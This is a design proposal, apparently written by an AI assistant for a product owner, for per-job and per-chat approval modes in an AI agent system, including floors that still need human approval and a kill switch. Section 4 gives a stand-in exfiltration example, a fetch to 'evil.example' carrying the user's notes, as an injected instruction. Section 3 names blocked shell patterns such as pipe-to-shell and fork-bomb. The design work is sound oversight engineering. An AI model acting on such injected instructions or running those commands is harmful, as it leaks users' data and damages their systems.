# Meshstead: approval modes (Ask, Yolo, later Auto)

Status: proposal, 2026-11-16, for Jeff. Docs only. Checked against `origin/dev` 3c314fc. Reads with the scheduling
design (`2026-11-16-scheduling-design.md` §7), the roadmap's §3a (who may approve) and the approval-clarity plan.
Every call not marked **Jeff** is *Claude's call*. Open calls are marked **OWNER CALL (Jeff)**.

**Jeff (2026-11-16):** "Per job. Also per chat. I should be able to /yolo and get fewer approval prompts.
Eventually I want to have an auto-mode that determines risk per action."

## 1. One primitive: an approval mode on a scope

A **scope** is a job, or one person in one chat thread. Its mode is one of three:
- **Ask** is the default and today's behaviour.
- **Yolo** allows every call the person could have approved on a card, except the floors (§3).
- **Auto** is only a name for now. Later it is a per-action risk check in the same seam.

**The seam.** One function decides every call: `Decide(call, context) → Allow(how) | Ask | Deny(why)`. It is the
only place a mode is read. It sits where `ApprovalHandlers` already chooses between a cover and a card (about lines
355-445 on `origin/dev`), and today's order stays:
1. **Deny**, with no card to cover. Three kinds:
   - the tool's own failure, such as a key in a URL (`WebFetchTool.KeyNeedAsync`);
   - unchecked secret placeholders;
   - the refusals: the agent was sent away, the room is gone, the speaker left, or the target is someone else's
     (`Approvals.SomeoneElses`).
2. **The existing covers, unchanged**: "allow for this turn" (`record.Allowances`) and standing rules
   (`StandingRules.FindAsync`, named turns only). Each is re-checked: its giver must still be able to approve this
   card now (`ApprovalAuthority.MayAllowForTurn` / `MayAlwaysAllow`).
3. **New: the mode.** Ask puts the card. Yolo allows unless a floor applies, in which case it puts the card. Auto
   would get Allow or Ask from its classifier, never a model-made Deny. A mode's grant goes through the same giver
   re-check, with the mode's holder as the giver. So yolo never approves what its holder couldn't approve by hand.

**What an Auto classifier would get** (the classifier itself is not designed here):
- the call;
- the tool's declared risk: `ToolEffect`, `BringsOutsideContent`, `ProvidesAddresses` and the new `SendsOut` (§4);
- the `Target`;
- the audience;
- whether the turn has read outside content (`ToolSends.ReadOutside`), and the turn's earlier steps.

It would return Allow or Ask, with a one-line reason.

**Audit, with no new log.** A covered call is written as today's covers are: `ApprovalRequested` then
`ApprovalDecided` in one write (`ApprovalHandlers.cs:428-430`), with `By` = the holder and a new
`ApprovalModes.Yolo`. The step record already keeps `ApprovedBy` and `ApprovedMode` (approval-clarity Task 1, on
`origin/dev`). `PromptBuilder.ApprovalLine` gains one case, "Allowed by {name}'s yolo.", which the agent and the
chat both see.

## 2. Where a mode is set

**A job.** See scheduling §7. The mode is set on the job's create or edit card, with a passkey step-up and an
acknowledgement that names the job's tools and connections, because nobody watches a job run. Floors that apply only
to jobs: a script-hash mismatch, no `job_manage`, and `JobsPaused` wins.

**A chat.** It is per **person** per thread: `ThreadMode { ThreadId, Person, Mode, Since, LastActiveAt }`.
- **How it is set.** There are no slash commands on `origin/dev` (the composer sends text as a message). The
  smallest honest mechanism is two doors to one endpoint, `PUT /api/threads/{id}/approval-mode`:
  - a **toggle in the chat header**;
  - **`/yolo` and `/yolo off`**, caught by `Composer.vue` before sending and never posted as a message, so the
    model never sees them.

  Only the signed-in person's own request sets it. **The model can never turn yolo on**: no tool or message text does.
- **Visible at all times**: a header pill "Yolo: Jeff" for everyone in the room; one tap or `/yolo off` ends it.
- **Raising it costs less than for a job,** because the person is present and watching each step.
  **OWNER CALL (Jeff) 1:** recommend **no passkey step-up** for chat yolo. The first time, the person sees a
  one-line acknowledgement: "Your agent will act on your own things in this chat without asking. Floors still
  ask."
- **How long it lasts.** **OWNER CALL (Jeff) 2:** recommend that it stays on until turned off, or until **8 hours**
  pass with no message from that person in that chat. So it doesn't survive overnight, and the next day starts in
  Ask.

**Shared rooms.** Authority follows what the action acts on (roadmap §3a).
- Jeff's yolo applies only to turns Jeff starts (speaker = Jeff).
- Within those turns it covers only cards whose target is **Jeff's own**: `Person(Jeff)` or his own workspace.
  - A room's or the org's things (a shared list, a room workspace) still put a card, to the asker or an admin in
    the room as today. Those things belong to everyone in the room.
  - A card that needs someone else's approval still goes to them.
- Yolo never makes a guest's or another member's data reachable: reads still go through the one visibility rule,
  and yolo touches approvals only.

**The org switch.** `ApprovalModesAllowed`, admin only, on by default. Off means every mode is read as Ask,
immediately. That is the kill switch, and `JobsPaused` sits beside it for jobs.

## 3. The floors (the one list)

Yolo never covers these. Each still asks or is still refused:
1. **Other people's things.** That means a target that isn't the holder's own: another person, a room or the org.
   Other members' and guests' data stays behind the visibility rule.
2. **Secrets.** A key going out fails outright, and so does a call with unchecked placeholders. There is no
   secret-reveal path to cover.
3. **A skill save after outside content.** On `origin/dev` this is a refusal, not a card (`SkillStore.cs:294`,
   `SkillCopy.ReadOutside`), so no mode can reach it. Keep it that way.
4. **Hardline patterns**, as Hermes blocks them even in yolo (`hermes-agent-loop-notes.md` ≈190). Here that means
   three rules from the existing danger table, `delete-all`, `pipe-to-shell` and `fork-bomb`, plus any command with
   two or more dangers (already "approve once only").
5. **Sending out after outside content** (below).
6. **Whatever the org switch turns off**, and `JobsPaused` for jobs.

Everything else the holder owns is covered, destructive tools included. Clearing your own list, or deleting in your
own workspace, is your own risk to take (feedback: the human is accountable).

## 4. Outside content

A turn that has read a web page, a search or mail is where injected instructions live.
- **Recommendation:** after outside content, yolo still covers calls on the holder's own things, but **not a call
  that sends something out of the install**.
- A need marks that with a new `SendsOut` flag. Today only `web_fetch`'s card for an address the turn composed
  itself sets it. Later, a mail send to an address does too.
- **Why:** sending out is the exfiltration path ("fetch `https://evil.example/?q=<your notes>`" must still ask),
  while marking your own mail read is your own risk. Stopping everything would make job yolo useless for every
  gated job, since a job's script output is outside content (scheduling §4).
- **Cost:** a research-then-send turn asks once. **OWNER CALL (Jeff) 3:** confirm this narrower rule, rather than
  turning yolo off for the whole turn after any outside read.

## 5. Slices

- **M0: the seam.** Move today's deny, cover and card steps into `Decide` with no behaviour change. The existing
  approval and standing-rule tests are the proof. This is small, and both modes need it.
- **M1: job yolo,** first thing in scheduling S2. It needs the passkey step-up endpoint, which is new on
  `origin/dev`, and `ApprovalModes.Yolo`.
- **M2: chat yolo.** It needs `ThreadMode`, the header toggle, `/yolo` in the composer, the 8-hour idle expiry, and
  the org switch. There is no step-up if OWNER CALL 1 holds. It **can ship before M1**, because it doesn't need the
  step-up or jobs.
- **Later: Auto**, a classifier behind the same seam. M1 and M2 are independent once M0 exists.

## 6. Tests that must fail on the bug

`yolo_never_covers_a_card_whose_target_is_another_persons_or_the_rooms` (shared room, two members);
`a_covered_call_is_recorded_allowed_by_yolo_and_the_agent_is_told`;
`after_outside_content_yolo_still_asks_for_a_composed_address_and_covers_a_list_add`; `the_model_cannot_set_a_mode`
(no tool or message text changes `ThreadMode`); `turning_the_org_switch_off_reads_every_mode_as_ask_at_once`;
`chat_yolo_lapses_after_eight_idle_hours` (the edge pinned by a pure test, Template note 44).

## 7. Open, for Jeff

1. Chat yolo without a passkey step-up, with a first-time acknowledgement (§2).
2. Chat yolo lasts until turned off, or 8 idle hours; it never survives overnight (§2).
3. After outside content, only sending out still asks (§4).
4. Destructive tools on your own things are covered by yolo, and only the three hardline rules and multi-danger
   commands always ask (§3). Is that the line, or should destructive tools always ask?
5. The org switch defaults to **on**: admins can turn yolo off, but members may use it unless they do.

## 8. What can we delete?

- **A separate "Run without asking" job setting.** It is the job's mode.
- **A second audit log.** The step record already says who approved and how.
- **Per-tool yolo lists and a rule matrix.** There is one mode per scope and one floor list.
- **A chat command framework.** Two words are caught by the composer, and they call the same endpoint as the
  toggle.
- **Designing Auto now.** Only its inputs are named.
